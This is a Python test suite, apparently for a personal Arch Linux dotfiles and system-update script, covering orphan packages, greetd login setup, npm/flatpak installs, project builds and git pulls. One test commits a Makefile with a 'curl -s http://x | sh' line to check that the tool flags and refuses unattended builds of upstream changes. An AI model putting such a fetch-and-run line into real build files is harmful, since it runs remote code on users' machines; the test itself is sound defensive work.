        (dots / "fish/staged.fish").write_text("echo staged-secret\n")
        g("add", "fish/staged.fish")   # a cancelled export review leaves new files staged
        self.env.update(GIT_CONFIG_GLOBAL="/dev/null")
        self.mock("curl", 'while [ $# -gt 0 ]; do [ "$1" = -T ] && cp "$2" "$CALLS.body"; shift; done')
        r = self.shell('SYSUP_REPORT_URL=https://ntfy.sh/t; check_local_changes; echo "WARN ${WARNINGS[*]}"; set +e; _send_report 0')
        self.assertRegex(r.stdout, r'WARN repo: \d+ file\(s\) changed here and not on GitHub\x1f\S')
        self.assertIn("3 file(s) changed here", r.stdout + r.stderr, r.stdout + r.stderr)
        self.assertTrue(Path(self.env["CALLS"] + ".body").exists(), r.stdout + r.stderr)
        body = Path(self.env["CALLS"] + ".body").read_text()
        self.assertIn("== Local repo changes", body)
        self.assertIn("+set a 2", body)
        self.assertIn("fish/new.fish", body)
        self.assertNotIn("echo new", body)   # new files: name only (public topic)
        self.assertIn("fish/staged.fish", body)
        self.assertNotIn("staged-secret", body)


class ListedOrphanTests(FixtureCase):
    def test_listed_orphan_is_kept_and_warned_once(self):
        self.plan("listed-packages.list", "lib32-mangohud\nsteam\n")
        self.mock("pacman", '[[ "$1" == -Qdtq ]] && printf "lib32-mangohud\\njunk-orphan\\n"; exit 0')
        self.mock("paru", 'echo lib32-mangohud; echo junk-orphan')
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"')
        r = self.shell('_remove_orphans\nAUDIT_ORPHAN_REMOVAL=false\ncheck_foreign_orphans\n'
                       'printf "W:%s\\n" "${WARNINGS[@]}"')
        self.assertIn("sudo pacman -Rns --noconfirm -- junk-orphan\n", (self.root / "calls").read_text(), r.stdout + r.stderr)
        self.assertEqual(r.stdout.count("W:listed but orphaned"), 1, r.stdout)
        self.assertIn("W:listed but orphaned (installed as a dependency, nothing needs it): lib32-mangohud", r.stdout)
        self.assertNotIn("junk-orphan —", r.stdout)

    def test_orphaned_keep_name_is_removed_not_warned(self):
        # 2026-12-18, Plancia: jfsutils ([paru].keep, installer base) warned "listed but orphaned" every run.
        self.plan("known-packages.list", "jfsutils\nsteam\n")
        self.plan("listed-packages.list", "steam\n")
        self.mock("pacman", '[[ "$1" == -Qdtq ]] && printf "jfsutils\\n"; exit 0')
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"')
        r = self.shell('_remove_orphans\nprintf "W:%s\\n" "${WARNINGS[@]}"')
        self.assertIn("sudo pacman -Rns --noconfirm -- jfsutils\n", (self.root / "calls").read_text(), r.stdout + r.stderr)
        self.assertNotIn("listed but orphaned", r.stdout)


class NvidiaSetupTests(FixtureCase):
    def run_setup(self, dropin):
        etc = self.root / "etc"
        (etc / "mkinitcpio.conf.d").mkdir(parents=True, exist_ok=True)
        (etc / "mkinitcpio.conf").write_text("HOOKS=(base systemd autodetect microcode kms modconf block)\n")
        if dropin:
            (etc / "mkinitcpio.conf.d/10-chwd-kms.conf").write_text("HOOKS=(${HOOKS[@]/kms/})\n")
        self.mock("chwd", "exit 0")
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; cat >/dev/null')
        return self.shell(f'SYSUP_ETC={etc}; SYSUP_FEATURES=nvidia; _nvidia_setup')

    def test_chwd_runs_when_kms_hook_left(self):
        r = self.run_setup(dropin=False)
        self.assertIn("sudo chwd -a -f", (self.root / "calls").read_text(), r.stdout + r.stderr)
        self.assertIn("reboot needed", r.stdout + r.stderr)

    def test_chwd_skipped_once_applied(self):
        self.run_setup(dropin=True)
        self.assertNotIn("chwd", (self.root / "calls").read_text())


class GraphicalLoginTests(FixtureCase):
    def setUp(self):
        super().setUp()
        self.etc = self.root / "etc"
        (self.etc / "systemd/system").mkdir(parents=True)
        (self.etc / "greetd").mkdir()
        self.sessions = self.root / "sessions"
        self.sessions.mkdir()
        (self.sessions / "niri.desktop").write_text("")
        self.cache = self.root / "greeter"
        self.env.update(SYSUP_ETC=str(self.etc), SYSUP_SESSIONS=str(self.sessions),
                        SYSUP_GREETER_CACHE=str(self.cache), USER="me")
        self.mock("sudo", '[ "$1" = cat ] && exec "$@"; printf "%s\\n" "sudo $*" >> "$CALLS"')
        self.mock("dms-greeter", 'printf "%s\\n" "dms-greeter $* privesc=$DMS_PRIVESC" >> "$CALLS"')
        self.mock("stat", 'echo "root:root 644"')

    def run_check(self, default_target):
        self.mock("systemctl", f'[ "$1" = get-default ] && echo {default_target}; exit 0')
        r = self.shell("_ensure_graphical_login\nprint_recap")
        calls = (self.root / "calls").read_text() if (self.root / "calls").exists() else ""
        return r, calls

    def test_tty_boot_with_other_dm_and_stock_greetd_is_fixed(self):
        (self.etc / "systemd/system/display-manager.service").symlink_to("/usr/lib/systemd/system/sddm.service")
        (self.etc / "greetd/config.toml").write_text('[default_session]\ncommand = "agreety --cmd /bin/sh"\n')
        r, calls = self.run_check("multi-user.target")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("sudo systemctl enable -f greetd.service", calls)
        self.assertIn("sudo systemctl set-default graphical.target", calls)
        self.assertIn("dms-greeter install --yes privesc=sudo", calls)
        self.assertIn("dms-greeter sync privesc=sudo", calls)

    def test_unreadable_greetd_config_is_repaired_not_set_up_again(self):
        (self.etc / "systemd/system/display-manager.service").symlink_to("/usr/lib/systemd/system/greetd.service")
        conf = self.etc / "greetd/config.toml"
        conf.write_text('command = "dms-greeter"\n')
        conf.chmod(0)
        self.mock("stat", 'echo "root:root 600"')
        self.mock("sudo", '[ "$1" = cat ] && exec "$@"; printf "%s\\n" "sudo $*" >> "$CALLS"\n'
                          '[ "$1" != chmod ] || /usr/bin/chmod "${@:2}"')
        r, calls = self.run_check("graphical.target")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn(f"sudo chmod 644 {conf}", calls)
        self.assertNotIn("dms-greeter install", calls)

    def services(self, desktops, units):
        """enable_services with greetd managed so far; returns (result, systemctl calls)."""
        self.plan("systemd-enable.list", units); self.plan("systemd-user.list", "")
        self.env.update(SYSUP_DESKTOPS=desktops)
        self.mock("sudo", 'echo "$*" >> "$CALLS"')
        self.mock("systemctl", 'exit 0')
        r = self.shell('mkdir -p "$STAMP_DIR"; echo "system greetd" > "$STAMP_DIR/managed-units"; _ensure_graphical_login() { echo LOGIN; }\n'
                       'enable_services; echo "MANAGED $(cat "$STAMP_DIR/managed-units")"')
        calls = (self.root / "calls").read_text() if (self.root / "calls").exists() else ""
        (self.root / "calls").unlink(missing_ok=True)
        return r, calls

    def test_back_to_niri_replaces_the_login_screen_without_starting_it(self):
        (self.etc / "systemd/system/display-manager.service").symlink_to("/usr/lib/systemd/system/plasmalogin.service")
        r, calls = self.services("niri", "greetd\n")
        self.assertIn("systemctl enable -f greetd", calls, r.stdout + r.stderr)
        self.assertNotIn("--now greetd", calls)

    def test_update_runs_services_optimize_chwd_and_cleanup(self):
        # 2026-12-19, user: what the services and optimize actions set up reaches every PC through --update.
        import re
        src = Path(self.env.get("SYSUP_SCRIPT", SCRIPT)).read_text()
        body = re.search(r"^update\(\) \{\n(.*?)^\}", src, re.S | re.M).group(1)
        for step in ("enable_services", "optimize_system", "_chwd_once", "_remove_obsolete", "_remove_replaced"):
            self.assertRegex(body, rf"(?m)^\s+{step}$")

    def test_chwd_is_stamped_only_after_it_finished(self):
        self.mock("chwd", 'exit 0')
        self.mock("sudo", 'echo "sudo $*" >> "$CALLS"; [ "$1" = chwd ] && exit ${CHWD_RC:-0}; exit 0')
        self.env["CHWD_RC"] = "1"
        r = self.shell('mkdir -p "$STAMP_DIR"; _chwd_once; [ -e "$STAMP_DIR/chwd-applied" ] && echo STAMPED')
        self.assertNotIn("STAMPED", r.stdout)
        self.env["CHWD_RC"] = "0"
        r = self.shell('_chwd_once; [ -e "$STAMP_DIR/chwd-applied" ] && echo STAMPED')
        self.assertIn("STAMPED", r.stdout, r.stderr)
        (self.root / "calls").unlink(missing_ok=True)
        self.shell("_chwd_once")
        self.assertFalse((self.root / "calls").exists())

    def test_obsolete_etc_files_go_unless_a_package_owns_them(self):
        (self.etc / "exampled").mkdir()
        (self.etc / "exampled/rules").write_text("x")
        (self.etc / "owned.conf").write_text("x")
        self.plan("obsolete-paths.list", "/etc/exampled\n/etc/owned.conf\n/home/x\n/etc/missing\n")
        self.mock("pacman", '[ "$1" = -Qqo ] && case "$2" in *owned.conf) exit 0;; esac; exit 1')
        self.mock("sudo", '"$@"')
        r = self.shell("_remove_obsolete")
        self.assertFalse((self.etc / "exampled").exists(), r.stdout + r.stderr)
        self.assertTrue((self.etc / "owned.conf").exists())
        self.assertIn("(not under /etc): /home/x", r.stdout + r.stderr)

    def test_own_build_files_go_once_the_package_is_installed(self):
        home = Path(self.env["HOME"])
        old, kept, data = home / ".local/bin/app", home / ".local/bin/other", home / ".config/app"
        for f in (old, kept, data):
            f.parent.mkdir(parents=True, exist_ok=True)
            f.write_text("x")
        self.plan("replaced-files.list", f"app-git\t~/.local/bin/app\nmissing\t~/.local/bin/other\napp-git\t{data}\n")
        self.mock("pacman", '[ "$1" = -Qq ] && [ "${@: -1}" = app-git ] && echo app-git && exit 0; exit 1')
        r = self.shell("_remove_replaced")
        self.assertFalse(old.exists(), r.stdout + r.stderr)
        self.assertTrue(kept.exists())   # its package is not installed yet
        self.assertTrue(data.exists())
        self.assertIn("outside ~/.local", r.stdout + r.stderr)

    def test_configured_machine_changes_nothing(self):
        mem = self.cache / ".local/state/memory.json"
        mem.parent.mkdir(parents=True)
        mem.write_text(json.dumps({"lastSessionId": str(self.sessions / "niri.desktop")}))
        (self.etc / "systemd/system/display-manager.service").symlink_to("/usr/lib/systemd/system/greetd.service")
        (self.etc / "greetd/config.toml").write_text('[default_session]\ncommand = "/usr/bin/dms-greeter --command niri"\n')
        r, calls = self.run_check("graphical.target")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(calls, "")

    def test_removed_session_in_memory_falls_back_to_niri(self):
        mem = self.cache / ".local/state/memory.json"
        mem.parent.mkdir(parents=True)
        mem.write_text(json.dumps({"lastSessionId": "/usr/share/wayland-sessions/gone-hyprland.desktop",
                                   "userSessions": {"me": {"sessionId": "/nope/sway.desktop"}}}))
        self.mock("sudo", '[ "$1" = cat ] && exec "$@"; [ "$1" = install ] && cat > "$CALLS.mem"; printf "%s\\n" "sudo $*" >> "$CALLS"')
        (self.etc / "systemd/system/display-manager.service").symlink_to("/usr/lib/systemd/system/greetd.service")
        (self.etc / "greetd/config.toml").write_text('command = "dms-greeter"\n')
        r, calls = self.run_check("graphical.target")
        self.assertIn("sudo install -d -o greeter -g greeter -m 0755 ", calls, r.stdout + r.stderr)
        self.assertIn("sudo install -o greeter -g greeter -m 0660 /dev/stdin", calls, r.stdout + r.stderr)
        written = json.loads(Path(self.env["CALLS"] + ".mem").read_text())
        niri = str(self.sessions / "niri.desktop")
        self.assertEqual(written["lastSessionId"], niri)
        self.assertEqual(written["userSessions"]["me"]["sessionId"], niri)

    def test_missing_niri_session_warns(self):
        (self.sessions / "niri.desktop").unlink()
        (self.etc / "systemd/system/display-manager.service").symlink_to("/usr/lib/systemd/system/greetd.service")
        (self.etc / "greetd/config.toml").write_text('command = "dms-greeter"\n')
        r, _ = self.run_check("graphical.target")
        self.assertIn("niri session missing", r.stdout)


class MissingManagersTests(FixtureCase):
    def test_npm_is_installed_before_global_tools(self):
        self.plan("npm-install.list", "example-tool\n")
        self.mock("sudo", '''[[ "$*" == "pacman -S --needed --noconfirm npm" ]] || exit 91; cat > "$(dirname "$0")/npm" <<'EOF'
#!/bin/bash
[[ "$1" == ls ]] && exit 0
echo "npm $*" >> "$CALLS"
EOF
chmod +x "$(dirname "$0")/npm"''')
        (self.bin / "chmod").symlink_to("/usr/bin/chmod")
        r = self.shell('install_user_tools')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"])
        self.assertTrue(calls.exists(), r.stdout + r.stderr)
        self.assertIn("npm i -g example-tool", calls.read_text())

    def test_flatpak_is_installed_and_flathub_added_before_apps(self):
        self.plan("flatpak-install.list", "org.example.App\n")
        (self.bin / "flatpak").unlink()
        (self.bin / "chmod").symlink_to("/usr/bin/chmod")
        self.mock("sudo", '''[[ "$*" == "pacman -S --needed --noconfirm flatpak" ]] || exit 91; cat > "$(dirname "$0")/flatpak" <<'EOF'
#!/bin/bash
[[ "$1" == info ]] && exit 1
echo "flatpak $*" >> "$CALLS"
EOF
chmod +x "$(dirname "$0")/flatpak"''')
        r = self.shell('_upgrade_system() { :; }; _install_list() { :; }; clean_caches() { :; }; install_all')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"])
        self.assertTrue(calls.exists(), r.stdout + r.stderr)
        lines = calls.read_text().splitlines()
        self.assertIn("flatpak install --system -y flathub org.example.App", lines)
        self.assertLess(lines.index("flatpak remote-add --if-not-exists flathub https://flathub.org/repo/flathub.flatpakrepo"), lines.index("flatpak install --system -y flathub org.example.App"))

    def test_failed_npm_install_is_recorded_without_running_tools(self):
        self.plan("npm-install.list", "example-tool\n")
        self.mock("sudo", "exit 42")
        r = self.shell('install_user_tools; print_recap')
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("npm-prerequisite", r.stdout)

    def test_existing_npm_is_used_without_system_install(self):
        self.plan("npm-install.list", "example-tool\n")
        self.mock("npm", '[[ "$1" == ls ]] && exit 0; [[ "$*" == "config get prefix" ]] && { echo "$HOME/.local"; exit 0; }; echo "npm $*" >> "$CALLS"')
        r = self.shell('install_user_tools')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(Path(self.env["CALLS"]).read_text(), "npm i -g example-tool\n")

    def test_npm_prefix_moved_to_local_before_installs(self):
        # npm's default prefix /usr makes `npm i -g` fail EACCES without sudo.
        self.plan("npm-install.list", "example-tool\n")
        self.mock("npm", '[[ "$1" == ls ]] && exit 0; [[ "$*" == "config get prefix" ]] && { echo /usr; exit 0; }; echo "npm $*" >> "$CALLS"')
        r = self.shell('install_user_tools')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        home = self.env["HOME"]
        self.assertEqual(Path(self.env["CALLS"]).read_text().splitlines(),
                         [f"npm config set prefix {home}/.local", "npm i -g example-tool"])

    def test_failed_npm_prefix_skips_installs(self):
        self.plan("npm-install.list", "example-tool\n")
        self.mock("npm", '[[ "$1" == ls ]] && exit 0; [[ "$*" == "config get prefix" ]] && { echo /usr; exit 0; }; echo "npm $*" >> "$CALLS"; [[ "$1" == config ]] && exit 1; exit 0')
        r = self.shell('install_user_tools; print_recap')
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("npm-prefix", r.stdout)
        self.assertNotIn("npm i -g", Path(self.env["CALLS"]).read_text())

    def test_failed_tool_install_shows_error_output(self):
        self.plan("npm-install.list", "example-tool\n")
        self.mock("npm", '[[ "$1" == ls ]] && exit 0; [[ "$*" == "config get prefix" ]] && { echo "$HOME/.local"; exit 0; }; echo "npm error code EACCES" >&2; exit 1')
        r = self.shell('install_user_tools; printf "N:%s\\n" "${_RESULT_NOTES[@]}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("      npm error code EACCES", r.stdout)
        self.assertIn("N:failed to install: example-tool (npm) — npm error code EACCES", r.stdout)

    def test_empty_lists_do_not_install_managers(self):
        self.plan("npm-install.list", "")
        r = self.shell('install_user_tools')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertFalse(Path(self.env["CALLS"]).exists())

    def test_listed_tool_attempts_to_install_missing_npm(self):
        self.plan("npm-install.list", "example-tool\n")
        self.mock("sudo", 'echo "sudo $*" >> "$CALLS"; exit 42')
        r = self.shell('install_user_tools; print_recap')
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(Path(self.env["CALLS"]).read_text(), "sudo pacman -S --needed --noconfirm npm\n")


class NiriFreshDeploymentTests(FixtureCase):
    def test_fresh_surface_deployment_provides_dms_includes_before_validation(self):
        import shutil
        niri = shutil.which("niri")
        if not niri:
            self.skipTest("niri is required for real configuration validation")
        (self.bin / "niri").symlink_to(niri)
        dotset = SCRIPT.parents[3] / "dotsets/viridjan"
        r = self.shell(f'SYSUP_DOTSET_DIR={shlex.quote(str(dotset))}; MACHINE=vj_surface; _stow_niri_cfg')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        live = self.home / ".config/niri"
        self.assertTrue((live / "config.kdl").exists(), r.stdout + r.stderr)
        self.assertTrue((live / "dms/colors.kdl").is_file())
        result = subprocess.run([niri, "validate", "-c", str(live / "config.kdl")], capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)


class CodexBootstrapTests(FixtureCase):
    def test_package_install_runs_codex_standalone_installer(self):
        (self.bin / "codex").unlink()
        r = self.shell('''
_upgrade_system() { :; }
_install_list() { :; }
install_user_tools() { :; }
clean_caches() { :; }
_run_pinned_sh() {
    echo "INSTALLER:$1"
    mkdir -p "$HOME/.local/bin"
    printf '#!/bin/bash\\necho codex-cli-test\\n' > "$HOME/.local/bin/codex"
    /usr/bin/chmod +x "$HOME/.local/bin/codex"
}
install_all
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("INSTALLER:https://chatgpt.com/codex/install.sh", r.stdout)
        self.assertTrue((self.home / ".local/bin/codex").is_file())


class ProjectBuildTests(FixtureCase):
    """[[repo]] `build`: pull fast-forward, rebuild only when HEAD moved."""

    def setUp(self):
        super().setUp()
        self.git = shutil.which("git", path="/usr/bin:/bin")
        self.origin = self.home / "origin"
        self.work = self.home / "Projects/app"
        g = lambda *a, cwd=None: subprocess.run([self.git, *a], cwd=cwd, check=True,
                                               capture_output=True, env={**self.env, "PATH": "/usr/bin:/bin"})
        self.g = g
        g("init", "-q", "-b", "main", str(self.origin))
        g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "one", cwd=self.origin)
        g("clone", "-q", str(self.origin), str(self.work))
        self.plan("project-builds.list", 'app\techo built >> "$CALLS"\n')
        # A real binary, not a shell function: `timeout git …` can't run functions.
        (self.bin / "git").unlink()
        (self.bin / "git").symlink_to(self.git)

    def run_update(self):
        return self.shell('update_projects\nprint_recap')

    def builds(self):
        calls = Path(self.env["CALLS"])
        return calls.read_text().count("built") if calls.exists() else 0

    def test_flagged_upstream_change_is_not_built_unattended(self):
        self.run_update()
        (self.origin / "Makefile").write_text("install:\n\tcurl -s http://x | sh\n")
        self.g("add", "Makefile", cwd=self.origin)
        self.g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "evil", cwd=self.origin)
        r = self.shell('INTERACTIVE=false; update_projects; print_recap')
        self.assertEqual(self.builds(), 1, r.stdout + r.stderr)
        self.assertFalse((self.work / "Makefile").exists())   # not even pulled
        self.assertIn("upstream adds download/exec lines", r.stdout)
        self.assertIn("project-app.diff", r.stdout)

    def commit(self, name, text):
        (self.origin / name).write_text(text)
        self.g("add", name, cwd=self.origin)
        self.g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", name, cwd=self.origin)

    def test_markdown_quoting_commands_is_not_flagged(self):
        self.run_update()
        self.commit("AGENTS.md", "Processes run with argv, never `sh -c` with data in it.\n")
        r = self.shell('INTERACTIVE=false; update_projects; print_recap')
        self.assertNotIn("upstream adds download/exec lines", r.stdout)
        self.assertEqual(self.builds(), 2, r.stdout + r.stderr)

    def test_builds_once_then_only_after_new_commit(self):
        r = self.run_update()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.builds(), 1)
        self.run_update()
        self.assertEqual(self.builds(), 1)
        self.g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "two", cwd=self.origin)
        r = self.run_update()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.builds(), 2)

    def test_local_changes_are_not_pulled_or_built(self):
        (self.work / "wip.txt").write_text("mine")
        self.g("add", "wip.txt", cwd=self.work)
        r = self.run_update()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.builds(), 0)
        self.assertIn("local changes", r.stdout)

    def test_untracked_file_does_not_block_the_build(self):
        (self.work / "SUGGESTIONS.md").write_text("notes")
        r = self.run_update()
        self.assertEqual(self.builds(), 1, r.stdout + r.stderr)
        self.assertNotIn("local changes", r.stdout)

    def test_failed_build_is_recorded_without_aborting(self):
        self.plan("project-builds.list", "app\tfalse\n")
        r = self.shell(f'git() {{ {self.git} "$@"; }}\nupdate_projects\necho AFTER\nprint_recap')
        self.assertIn("AFTER", r.stdout)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("build:app", r.stdout)
        self.assertFalse((self.home / ".local/state/dots/builds/app").exists())


class PostRunFixTests(FixtureCase):
    """Fixes offered after the recap: answers come from stdin, _fix_tty is forced."""

    def answer(self, body, answers):
        return subprocess.run(["/usr/bin/bash", "-c", 'source "$SCRIPT"\n_fix_tty() { return 0; }\n' + body],
                              env=self.env, text=True, capture_output=True, timeout=10, input=answers)

    def stow_fixture(self, live, repo_text="same"):
        repo = self.home / "Projects/dots"
        (repo / "sample").mkdir(parents=True)
        (repo / "sample/config file").write_text(repo_text)
        (self.home / "config file").write_text(live)
        # -n reports the conflict while the live file exists; a real stow logs its args.
        self.mock("stow", '''
case " $* " in
  *" -n "*) [[ -f "$HOME/config file" ]] && { echo '  * cannot stow sample/config file over existing target config file since neither a link nor a directory and --adopt not specified' >&2; exit 1; }; exit 0 ;;
  *) printf 'stow %s\\n' "$*" >> "$CALLS" ;;
esac''')
        for name in ("cmp", "diff", "realpath"):
            (self.bin / name).symlink_to(Path("/usr/bin") / name)
        return repo

    def queue_stow(self):
        return 'cd "$HOME/Projects/dots"; _queue_fix stow "$PWD"$\'\\x1f--restow\\x1f-t\\x1f\'"$HOME"$\'\\x1fsample\'\nprint_recap\n'

    def test_identical_conflict_becomes_link(self):
        self.stow_fixture("same")
        r = self.answer("_init_runtime\n" + self.queue_stow(), "\n")
        self.assertFalse((self.home / "config file").exists(), r.stdout + r.stderr)
        self.assertIn("stow --restow -t", Path(self.env["CALLS"]).read_text())

    def test_live_wins_copies_into_repo_with_backup(self):
        repo = self.stow_fixture("live edit", "repo text")
        r = self.answer("_init_runtime\n" + self.queue_stow(), "l\n")
        self.assertEqual((repo / "sample/config file").read_text(), "live edit", r.stdout + r.stderr)
        backups = list((self.home / ".state/dots").glob("fix-backup-*/repo/config file"))
        self.assertEqual([b.read_text() for b in backups], ["repo text"])

    def test_skip_leaves_conflict_alone(self):
        self.stow_fixture("live edit", "repo text")
        r = self.answer("_init_runtime\n" + self.queue_stow(), "\n")
        self.assertEqual((self.home / "config file").read_text(), "live edit")

    def test_no_terminal_offers_nothing(self):
        self.stow_fixture("same")
        r = self.shell("_init_runtime\n" + self.queue_stow())
        self.assertTrue((self.home / "config file").exists())
        self.assertNotIn("Fixes (", r.stdout)

    def test_conflict_names_only_installed_exact(self):
        log = self.root / "log"
        log.write_text(":: foo-bin-1.2-1 and foo-1.0-1 are in conflict\n"
                       ":: Conflicts found:\n    bar-bin: bar\nerror: unresolvable package conflicts detected\n")
        self.mock("pacman", 'case "$3" in foo|bar) echo "$3" ;; *) exit 1 ;; esac')
        r = self.shell(f'_conflict_names "{log}"')
        self.assertEqual(r.stdout.split(), ["bar", "foo"], r.stderr)

    def test_failed_build_is_queued(self):
        log = self.root / "log"
        log.write_text("error: packages failed to build: broken-pkg-1.0-1\n")
        r = self.shell(f'_init_runtime\n_queue_aur_fails "{log}"\nprintf "%s\\n" "${{_FIXES[@]}}"')
        self.assertIn("aur\tbroken-pkg", r.stdout, r.stderr)


class RepoCurrentTests(FixtureCase):
    def run_check(self, behind, answer):
        self.mock("git", f'''
case "$*" in
  *"rev-parse"*) echo origin/main ;;
  *"rev-list"*) echo {behind} ;;
  *" log "*) i=0; while ((i++ < 100000)); do echo "$i commit"; done ;;   # long output: a pipe closed early would SIGPIPE it
  *" pull "*) echo pull >> "$CALLS" ;;
esac''')
        self.mock("timeout", 'shift; "$@"')
        return self.run_check_raw(answer)

    def run_check_raw_cmd(self, cmd):
        return subprocess.run(["/usr/bin/bash", "-c", 'source "$SCRIPT"\n_fix_tty() { return 0; }\n'
                               'exec() { echo "EXEC $*"; exit 0; }\n' + cmd],
                              env=self.env, text=True, capture_output=True, timeout=10, input="")

    def run_check_raw(self, answer):
        return subprocess.run(["/usr/bin/bash", "-c", 'source "$SCRIPT"\n_fix_tty() { return 0; }\n'
                               'exec() { echo "EXEC $*"; }\n_check_repo_current --update\necho DONE'],
                              env=self.env, text=True, capture_output=True, timeout=10, input=answer)

    def test_behind_pulls_and_relaunches_without_asking(self):
        r = self.run_check(3, "")
        self.assertIn("pull", Path(self.env["CALLS"]).read_text())
        self.assertIn("EXEC " + str(self.home / "Projects/dots/scripts/.local/bin/sysup") + " --update", r.stdout)

    def test_failed_pull_continues_with_this_version(self):
        self.run_check(3, "")   # writes the mock; make pull fail
        self.mock("git", Path(self.bin / "git").read_text().replace('echo pull >> "$CALLS" ;;', 'exit 1 ;;'))
        r = self.run_check_raw("")
        self.assertNotIn("EXEC", r.stdout)
        self.assertIn("pull failed", r.stdout + r.stderr)
        self.assertIn("DONE", r.stdout)

    def test_changed_plugin_lock_does_not_stop_the_pull(self):
        def git(*args):
            subprocess.run(["/usr/bin/git", "-c", "user.name=t", "-c", "user.email=t@t", *map(str, args)], check=True, capture_output=True)
        up, repo = self.home / "up", self.home / "Projects/dots"
        lock = "dotsets/viridjan/dms/.config/dms/plugins.lock.json"
        (up / lock).parent.mkdir(parents=True)
        git("init", "-q", "-b", "main", up)
        for text in ("one", "two"):
            (up / lock).write_text(text)
            git("-C", up, "add", ".")
            git("-C", up, "commit", "-q", "-m", text)
            if text == "one":
                shutil.rmtree(repo, ignore_errors=True)
                git("clone", "-q", up, repo)
        (repo / lock).write_text("mine")
        (self.bin / "git").unlink(missing_ok=True)
        (self.bin / "git").symlink_to("/usr/bin/git")
        self.mock("timeout", 'shift; "$@"')
        r = self.run_check_raw("")
        self.assertIn("EXEC", r.stdout, r.stdout + r.stderr)
        self.assertEqual((repo / lock).read_text(), "two")

    def test_edited_file_github_deleted_does_not_stop_the_pull(self):
        def git(*args):
            subprocess.run(["/usr/bin/git", "-c", "user.name=t", "-c", "user.email=t@t", *map(str, args)], check=True, capture_output=True)
        up, repo = self.home / "up", self.home / "Projects/dots"
        state = "dotsets/viridjan/VSCodium/.config/VSCodium/Network Persistent State"
        (up / state).parent.mkdir(parents=True)
        (up / state).write_text("one")
        git("init", "-q", "-b", "main", up); git("-C", up, "add", "."); git("-C", up, "commit", "-q", "-m", "one")
        shutil.rmtree(repo, ignore_errors=True); git("clone", "-q", up, repo)
        git("-C", up, "rm", "-q", state); git("-C", up, "commit", "-q", "-m", "untrack")
        (repo / state).write_text("mine")
        (self.bin / "git").unlink(missing_ok=True); (self.bin / "git").symlink_to("/usr/bin/git")
        self.mock("timeout", 'shift; "$@"')
        r = self.run_check_raw("")
        self.assertIn("EXEC", r.stdout, r.stdout + r.stderr)
        self.assertFalse((repo / state).exists())
        backups = list((self.home / ".state/dots").glob("pull-deleted-*/" + state))
        self.assertEqual([b.read_text() for b in backups], ["mine"])

    def test_follow_repo_puts_back_githubs_version_and_keeps_app_files(self):
        def git(*args):
            subprocess.run(["/usr/bin/git", "-c", "user.name=t", "-c", "user.email=t@t", *map(str, args)], check=True, capture_output=True)
        up, repo = self.home / "up", self.home / "Projects/dots"
        prof = "profiles/surface.toml"
        (up / "profiles").mkdir(parents=True)
        (up / prof).write_text("github\n")
        git("init", "-q", "-b", "main", up); git("-C", up, "add", "."); git("-C", up, "commit", "-q", "-m", "one")
        shutil.rmtree(repo, ignore_errors=True); git("clone", "-q", up, repo)
        (repo / prof).write_text("edited here\n")
        (repo / "app-state.json").write_text("{}")
        (self.bin / "git").unlink(missing_ok=True); (self.bin / "git").symlink_to("/usr/bin/git")
        self.mock("timeout", 'shift; "$@"')
        r = self.run_check_raw_cmd('_has_feature() { [[ $1 == follow-repo ]]; }\n_check_repo_current --update; echo DONE\n'
                                   'check_local_changes; echo "DIFF=$_LOCAL_DIFF"')
        self.assertEqual((repo / prof).read_text(), "github\n", r.stdout + r.stderr)
        self.assertTrue((repo / "app-state.json").exists())                      # app files are left alone
        backups = list((self.home / ".state/dots").glob("follow-repo-*/" + prof))
        self.assertEqual([b.read_text() for b in backups], ["edited here\n"])
        self.assertIn("repo: same as GitHub", r.stdout)                          # app-state.json not reported
        self.assertIn("DIFF=\n", r.stdout)
        self.assertNotIn("WARNING", r.stdout)

    def test_autostash_conflict_does_not_relaunch(self):
        """git pull --rebase --autostash exits 0 when the stash pop conflicts."""
        self.mock("git", '''
case "$*" in
  *"rev-parse"*) echo origin/main ;;
  *"rev-list"*) echo 3 ;;
  *"--ff-only"*) : > "$CALLS.pulled"; exit 1 ;;
  *"--diff-filter=U"*) [[ -e "$CALLS.pulled" ]] && echo build-times.tsv ;;
esac''')
        self.mock("timeout", 'shift; "$@"')
        r = self.run_check_raw("")
        self.assertNotIn("EXEC", r.stdout)
        self.assertIn("conflict markers", r.stdout + r.stderr)
        self.assertNotIn("DONE", r.stdout)   # stops: the tree on disk has conflict markers
        self.assertNotEqual(r.returncode, 0)

    def real_git(self):
        """Bare upstream, this machine's clone (dots) and another machine's (other), both at commit a."""
        (self.bin / "git").unlink()
